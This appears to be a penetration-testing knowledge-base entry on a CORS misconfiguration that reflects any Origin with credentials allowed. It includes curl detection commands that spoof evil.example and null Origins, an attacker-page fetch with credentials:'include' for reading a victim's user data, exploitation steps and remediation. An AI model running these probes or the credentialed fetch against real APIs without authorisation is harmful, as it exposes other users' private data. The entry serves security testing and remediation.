---
title: CORS Misconfiguration (Reading Other Users' API Data with Credentials)
cve: None (configuration flaw)
severity: high
cvss: 8.1
product: In-house API (reflects Origin + ACAC:true)
versions: Any
ports: 80, 443
keywords: cors, cross-origin, with credentials, origin, disclosure
entry: Origin reflection with Allow-Credentials: true
verified: false
sources: Compiled from public sources (configuration flaw category)
---

## Fingerprinting

```bash
curl -s -D- -o /dev/null 'https://target/api/user/info' -H 'Origin: https://evil.example' | grep -i 'access-control'
```

## Prerequisites

- The API uses Cookie authentication; CORS reflects any Origin and allows credentials.

## PoC

```bash
# 1) Detection
curl -s -D- -o /dev/null 'https://target/api/user/info' -H 'Origin: https://evil.example' \
  | grep -iE 'access-control-allow-(origin|credentials)'
# Response with ACAO: https://evil.example + ACAC: true = hit

# 2) Retry with null Origin (some gateways only block non-null)
curl -s -D- -o /dev/null 'https://target/api/user/info' -H 'Origin: null' | grep -i access-control

# 3) Verify exploitability: lure the victim to open a page that reads the endpoint
#    attacker page: fetch('https://target/api/user/info',{credentials:'include'})
```

## Exploitation Steps

1. First inspect the response headers (read-only);
2. Confirm the reflected Origin + `ACAC:true`;
3. Build a PoC page (opening it locally is enough) to prove user data can be read;
4. Evidence: the two response header lines + the fields read by the page.

## Remediation and Mitigation

- Origin whitelist; disable `ACAC:true` on sensitive endpoints; CSRF token / SameSite.

## References

- OWASP CORS configuration guide; CWE-942.
